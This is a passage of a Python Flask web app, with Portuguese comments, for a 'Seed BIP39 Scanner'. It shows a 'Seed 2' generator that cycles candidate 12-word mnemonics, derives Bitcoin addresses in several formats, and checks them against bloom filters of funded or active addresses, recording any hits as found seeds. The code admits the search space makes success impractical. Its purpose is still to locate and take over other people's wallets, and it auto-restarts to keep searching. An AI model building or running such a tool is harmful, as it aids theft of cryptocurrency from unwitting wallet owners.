  es.addEventListener('check', e=>{ try{ feedLinha(JSON.parse(e.data)); }catch(_){} });
  let novas = 0;
  es.addEventListener('historico', e=>{
    try{ feedLinha(JSON.parse(e.data)); }catch(_){}
    novas++; if(novas % 3 === 0 && offsetNoTopo()) recarregar();
  });
  es.addEventListener('found', e=>{
    try{ feedLinha(JSON.parse(e.data)); }catch(_){}
    $('status-badge').textContent='ENCONTRADA!';
    $('status-badge').className='status-found';
    if(offsetNoTopo()) recarregar();
  });
  es.onerror = ()=>{ if(!running && es){ es.close(); es=null; } };
}
function offsetNoTopo(){
  // so recarrega automatico se o usuario esta no topo e ordenando por recentes
  return $('results').scrollTop < 60 && $('ordem').value === 'recente' && !$('busca').value.trim();
}

function initPage(){
  fetch('/api/status').then(r=>r.json()).then(d=>{
    aplicarStats(d);
    if(d.running){ running=true; setRunUI(true); }
    connectSSE();
  }).catch(()=>connectSSE());
  recarregar();
}
initPage();
</script>
</body>
</html>"""


# ======================= SEED 2 - RODAS INDEPENDENTES =======================
# 12 rodas BIP39 girando AO MESMO TEMPO, cada uma numa velocidade DIFERENTE e
# incomensuravel (razoes irracionais via raiz de primos). Elas NAO esperam umas
# pelas outras (nao e odometro/contador com carry): todas rodam desde o inicio,
# so que em ritmos diferentes, e vao se MISTURANDO. A cada passo le-se o
# alinhamento atual das 12 rodas = um candidato; se o checksum BIP39 bate,
# deriva e checa nos blooms (saldo + atividade), reusando o motor do scanner.
# As velocidades incomensuraveis deixam a sequencia APERIODICA (nunca entra em
# ciclo curto). Honesto: o espaco ainda e 2048^12; isto e um GERADOR diferente
# (mistura mecanica), NAO um atalho pra achar mais rapido.
import math as _s2math
import random as _s2random
import sys as _s2sys

# Reusa a cobertura COMPLETA e ja validada do seed1 (Taproot bc1p + Electrum),
# que fica no projeto seed.voraxus. Se nao der pra importar, cai no _seed_tudo
# (BIP44/49/84) e o Seed 2 segue funcionando.
SEED1_DIR = os.environ.get("SEED1_CORE_DIR", "/opt/seed.voraxus.com")
try:
    if SEED1_DIR not in _s2sys.path:
        _s2sys.path.insert(0, SEED1_DIR)
    import seed1_core as _S1
    _S1_OK = True
except Exception:
    _S1 = None
    _S1_OK = False

_S2_PRIMOS = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37]
# palavras/passo por roda: raiz de primo (ratios irracionais => sem ciclo curto)
# vezes decaimento geometrico (roda 1 rapida ... roda 12 lentissima). Roda 1 ~1.0.
_S2_VEL = [(0.42 ** i) * _s2math.sqrt(_S2_PRIMOS[i]) for i in range(12)]
_S2_VEL = [v / _S2_VEL[0] for v in _S2_VEL]

_seed2 = {"running": False, "run_id": 0, "passos": 0, "validas": 0,
          "achados": 0, "vel": 0.0, "idx": [0] * 12, "acc": []}
_seed2_lock = threading.Lock()
SEED2_FILE = os.path.join(_DIR, "seed2_estado.json")


def _seed2_load():
    try:
        with open(SEED2_FILE, encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def _seed2_save():
    # Guarda a POSICAO das 12 rodas + contadores, pra retomar de onde parou sem
    # repetir. Os ACHADOS (com saldo/historico) ficam no SQLite seeds.db, gravados
    # por _confirma_seed_e_emite - isto aqui so marca ate onde ja testou.
    try:
        with open(SEED2_FILE, "w", encoding="utf-8") as f:
            json.dump({"acc": _seed2.get("acc", []), "passos": _seed2["passos"],
                       "validas": _seed2["validas"], "achados": _seed2["achados"],
                       "running": _seed2["running"]}, f)
    except Exception:
        pass


def _seed2_loop(rid):
    if not _BIP39_OK or not BIP39_WORDS:
        _seed2["running"] = False
        return
    val = Bip39MnemonicValidator()
    acc = _seed2.get("acc") or []
    if len(acc) != 12:                                    # 1a vez: fases variadas
        acc = [_s2random.random() * 2048.0 for _ in range(12)]
    else:                                                 # retoma de onde parou
        acc = [float(x) % 2048.0 for x in acc]
    t_emit = 0.0
    t_vel = time.perf_counter()
    t_save = time.perf_counter()
    c_vel = 0
    while _seed2["running"] and _seed2["run_id"] == rid:
        idxs = []
        for i in range(12):
            acc[i] = (acc[i] + _S2_VEL[i]) % 2048.0
            idxs.append(int(acc[i]))
        _seed2["passos"] += 1
        c_vel += 1
        frase = " ".join(BIP39_WORDS[j] for j in idxs)
        try:
            itens = []
            bip39_ok = val.IsValid(frase)
            elec_ok = _S1_OK and _S1.electrum_v2_is_valid(frase)
            if bip39_ok or elec_ok:
                _seed2["validas"] += 1
            if bip39_ok:
                if _S1_OK:
                    itens.extend(_S1.itens_bip39(frase))   # BIP44/49/84/86 (Taproot incl.)
                else:
                    bc1q, h160, ends = _seed_tudo(frase)   # fallback: BIP84/49/44
                    for pn, ad in ends:
                        itens.append((pn, ad, h160 if ad == bc1q else None))
            if elec_ok:                                     # tambem como seed Electrum
                for tipo, ad in _S1.addrs_from_electrum_v2(frase).items():
                    itens.append((tipo, ad, None))
            achou = False
            for tipo, addr, h160 in itens:
                hit = (_BLOOM is not None and h160 is not None and bloom_tem(h160))
                if (not hit) and _BLOOM_ATIV is not None and bloom_atividade_tem(addr):
                    hit = True
                if hit:
                    _confirma_seed_e_emite(frase, tipo, addr)
                    achou = True
            if achou:
                _seed2["achados"] += 1
        except Exception:
            pass
        now = time.perf_counter()
        if now - t_vel >= 1.0:
            _seed2["vel"] = c_vel / (now - t_vel)
            c_vel = 0
            t_vel = now
        if now - t_emit > 0.1:
            t_emit = now
            _seed2["idx"] = idxs
            _seed2["acc"] = acc
            emit("odo2", {"idx": idxs, "frase": frase,
                          "passos": _seed2["passos"], "validas": _seed2["validas"],
                          "achados": _seed2["achados"], "vel": round(_seed2["vel"], 1)})
        if now - t_save > 5.0:                            # salva a posicao (retomar sem repetir)
            t_save = now
            _seed2["acc"] = acc
            _seed2_save()
    _seed2["acc"] = acc                                    # ao parar/encerrar: salva a posicao
    _seed2_save()


SEED2_HTML = r"""<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow, noarchive, nosnippet">
<title>Seed 2 - Rodas</title>
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
body{background:#070b14;color:#d1d5db;font-family:system-ui,-apple-system,sans-serif;padding:18px;min-height:100vh}
a{color:#8fd0ff}
.top{display:flex;align-items:center;gap:14px;flex-wrap:wrap;margin-bottom:12px}
.top h1{font-size:1.05rem;color:#f3f4f6;letter-spacing:.04em}
.top h1 span{color:#f59e0b}
.voltar{font-size:.8rem;text-decoration:none;padding:7px 12px;border:1px solid #1a2340;border-radius:7px;background:#0f1629}
.banner{background:#0f1629;border:1px solid #1a2340;border-left:3px solid #f59e0b;border-radius:9px;padding:11px 14px;font-size:.82rem;color:#9fb0c8;line-height:1.5;margin-bottom:14px}
.banner b{color:#e5e7eb}
.painel{background:#0a0f1c;border:1px solid #1a2340;border-radius:12px;padding:16px}
.reels{display:flex;gap:6px;justify-content:center;position:relative;background:#05070e;border-radius:10px;border:1px solid #1a2340;padding:10px 8px}
.payband{position:absolute;left:8px;right:8px;top:50%;height:28px;margin-top:-14px;border-top:1px solid rgba(245,158,11,.5);border-bottom:1px solid rgba(245,158,11,.5);background:rgba(245,158,11,.07);pointer-events:none;z-index:2}
.reel{width:82px;position:relative}
.reel-win{height:234px;overflow:hidden;position:relative}
.col{position:absolute;left:0;right:0;top:0;will-change:transform}
.w{height:26px;line-height:26px;text-align:center;font-size:12px;color:#415066;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.lab{text-align:center;font-size:10px;color:#5b6b85;margin-top:5px;letter-spacing:.03em}
.frase{margin:14px 0 4px;text-align:center;font-size:13px;color:#8ff0bf;word-break:break-word;min-height:20px}
.nums{display:flex;gap:10px;flex-wrap:wrap;justify-content:center;margin-top:12px}
.num{background:#0f1629;border:1px solid #1a2340;border-radius:8px;padding:8px 14px;text-align:center;min-width:100px}
.num .lbl{font-size:10px;color:#6b7280;text-transform:uppercase;letter-spacing:.05em}
.num .val{font-size:18px;font-weight:700;color:#e5e7eb}
.ctrls{display:flex;gap:8px;justify-content:center;margin-top:14px;flex-wrap:wrap}
.ctrls button{padding:11px 22px;border:0;border-radius:8px;font-weight:700;cursor:pointer;font-family:inherit}
.ini{background:#13492f;color:#8ff0bf}.par{background:#5a1616;color:#ffb3b3}
.foot{margin-top:14px;font-size:.76rem;color:#6b7280;text-align:center;line-height:1.5}
.estado{font-size:.8rem;color:#6b7280;margin-left:auto}
</style>
</head>
<body>
  <div class="top">
    <h1>SEED <span>2</span> - rodas independentes</h1>
    <a class="voltar" href="/">voltar ao painel</a>
    <span class="estado" id="estado">parado</span>
  </div>

  <div class="banner">
    12 rodas BIP39 girando <b>ao mesmo tempo</b>, cada uma numa velocidade diferente e
    incomensuravel (raiz de 2, de 3, de 5...) - elas <b>nao esperam</b> umas pelas outras.
    A roda 1 e a mais rapida, a 12 a mais lenta. O que esta na <b>linha laranja</b> e a seed
    sendo testada agora; cada alinhamento valido e testado em BIP44/49/84, Taproot (bc1p) e
    Electrum, e checado nos blooms. Honesto: o espaco ainda e 2048^12 - isto nao acha mais rapido, e so um gerador
    diferente (mistura de rodas, aperiodico), pra ver o que esta sendo testado e como.
  </div>

  <div class="painel">
    <div class="reels" id="reels"><div class="payband"></div></div>
    <div class="frase" id="frase">--</div>
    <div class="nums">
      <div class="num"><div class="lbl">Passos</div><div class="val" id="n-passos">0</div></div>
      <div class="num"><div class="lbl">Seeds validas</div><div class="val" id="n-validas">0</div></div>
      <div class="num"><div class="lbl">Velocidade</div><div class="val" id="n-vel">0/s</div></div>
      <div class="num"><div class="lbl">Achados</div><div class="val" id="n-achados">0</div></div>
    </div>
    <div class="ctrls">
      <button class="ini" onclick="iniciar()">INICIAR</button>
      <button class="par" onclick="parar()">PARAR</button>
    </div>
    <div class="foot" id="foot">carregando wordlist...</div>
  </div>

<script>
var WL=[], reels=[], ROW=26, WIN=10, CEN=4;
function build(){
  var host=document.getElementById('reels');
  for(var i=0;i<12;i++){
    var reel=document.createElement('div'); reel.className='reel';
    var win=document.createElement('div'); win.className='reel-win';
    var col=document.createElement('div'); col.className='col';
    var rows=[];
    for(var r=0;r<WIN;r++){var d=document.createElement('div'); d.className='w'; col.appendChild(d); rows.push(d);}
    win.appendChild(col); reel.appendChild(win);
    var lab=document.createElement('div'); lab.className='lab'; lab.textContent='roda '+(i+1); reel.appendChild(lab);
    host.appendChild(reel);
    reels.push({posCont:0, posShown:0, rows:rows, col:col});
  }
}
function setTarget(idxs){
  for(var i=0;i<12;i++){
    var R=reels[i];
    var baseMod=((R.posCont%2048)+2048)%2048;
    var delta=(((idxs[i]-Math.floor(baseMod))%2048)+2048)%2048;   // sempre pra frente
    R.posCont+=delta;
  }
}
function frame(){
  for(var i=0;i<12;i++){
    var R=reels[i];
    var gap=R.posCont-R.posShown;
    R.posShown = (Math.abs(gap)<0.001) ? R.posCont : R.posShown+gap*0.16;
    var base=Math.floor(R.posShown), frac=R.posShown-base;
    for(var r=0;r<WIN;r++){
      var wi=(((base+r-CEN)%2048)+2048)%2048;
      R.rows[r].textContent = WL.length ? WL[wi] : '.';
    }
    R.col.style.transform='translateY('+(-frac*ROW).toFixed(2)+'px)';
  }
  requestAnimationFrame(frame);
}
function setEstado(run){
  var e=document.getElementById('estado');
  e.textContent=run?'RODANDO':'parado';
  e.style.color=run?'#34d399':'#6b7280';
}
function onStats(d){
  if(d.idx) setTarget(d.idx);
  if(d.frase) document.getElementById('frase').textContent=d.frase;
  document.getElementById('n-passos').textContent=(d.passos||0).toLocaleString('pt-BR');
  document.getElementById('n-validas').textContent=(d.validas||0).toLocaleString('pt-BR');
  document.getElementById('n-achados').textContent=(d.achados||0).toLocaleString('pt-BR');
  document.getElementById('n-vel').textContent=(d.vel||0).toLocaleString('pt-BR')+'/s';
}
function iniciar(){fetch('/seed2/api/start',{method:'POST'}).then(()=>setEstado(true));}
function parar(){fetch('/seed2/api/stop',{method:'POST'}).then(()=>setEstado(false));}
var es=new EventSource('/api/events');
es.addEventListener('odo2', function(e){onStats(JSON.parse(e.data));});
fetch('/seed2/api/wordlist').then(r=>r.json()).then(function(w){
  WL=w; document.getElementById('foot').textContent=
    'wordlist 2048 carregada. A roda 12 so vira uma vez a cada bilhoes de passos - por isso ela fica quase parada: e a impossibilidade do espaco completo ficando visivel.';
});
fetch('/seed2/api/status').then(r=>r.json()).then(function(s){
  setEstado(s.running);
  onStats({idx:s.idx, passos:s.passos, validas:s.validas, achados:s.achados, vel:s.vel});
});
build(); requestAnimationFrame(frame);
</script>
</body>
</html>"""


@app.route("/seed2")
def seed2_page():
    return Response(SEED2_HTML, mimetype="text/html")


@app.route("/seed2/api/wordlist")
def seed2_wordlist():
    return jsonify(BIP39_WORDS)


@app.route("/seed2/api/start", methods=["POST"])
def seed2_start():
    with _seed2_lock:
        if not _seed2["running"]:
            _seed2["run_id"] += 1
            _seed2["running"] = True
            threading.Thread(target=_seed2_loop, args=(_seed2["run_id"],), daemon=True).start()
    return jsonify(ok=True, running=True)


@app.route("/seed2/api/stop", methods=["POST"])
def seed2_stop():
    _seed2["running"] = False
    _seed2_save()                                          # guarda a posicao ao parar
    return jsonify(ok=True, running=False)


@app.route("/seed2/api/status")
def seed2_status():
    return jsonify(running=_seed2["running"], passos=_seed2["passos"],
                   validas=_seed2["validas"], achados=_seed2["achados"],
                   vel=round(_seed2["vel"], 1), idx=_seed2["idx"],
                   local=(_BLOOM is not None), atividade=(_BLOOM_ATIV is not None))


if __name__ == "__main__":
    print("=" * 50)
    print("Seed BIP39 Scanner - Painel Web")
    print("Porta %d" % PORT)
    print("=" * 50)
    _db_init()
    carregar_bloom()
    carregar_bloom_atividade()
    # respeita um PARAR manual salvo: se o usuario parou de vez, nao auto-inicia.
    state["parado_manual"] = bool(load_progress().get("parado_manual", False))
    threading.Thread(target=supervisor_worker, daemon=True).start()
    # Seed 2 e INDEPENDENTE do scanner acima (estado proprio; so o PARAR dele o
    # para). Retoma a posicao salva (continua sem repetir) e, se estava rodando,
    # religa sozinho - restart do servico nao zera mais o Seed 2.
    _s2prev = _seed2_load()
    if isinstance(_s2prev.get("acc"), list) and len(_s2prev["acc"]) == 12:
        _seed2["acc"] = _s2prev["acc"]
    _seed2["passos"] = _s2prev.get("passos", 0)
    _seed2["validas"] = _s2prev.get("validas", 0)
    _seed2["achados"] = _s2prev.get("achados", 0)
    if _s2prev.get("running", True):
        _seed2["run_id"] += 1
        _seed2["running"] = True
        threading.Thread(target=_seed2_loop, args=(_seed2["run_id"],), daemon=True).start()
    app.run(host="127.0.0.1", port=PORT, debug=False, threaded=True)
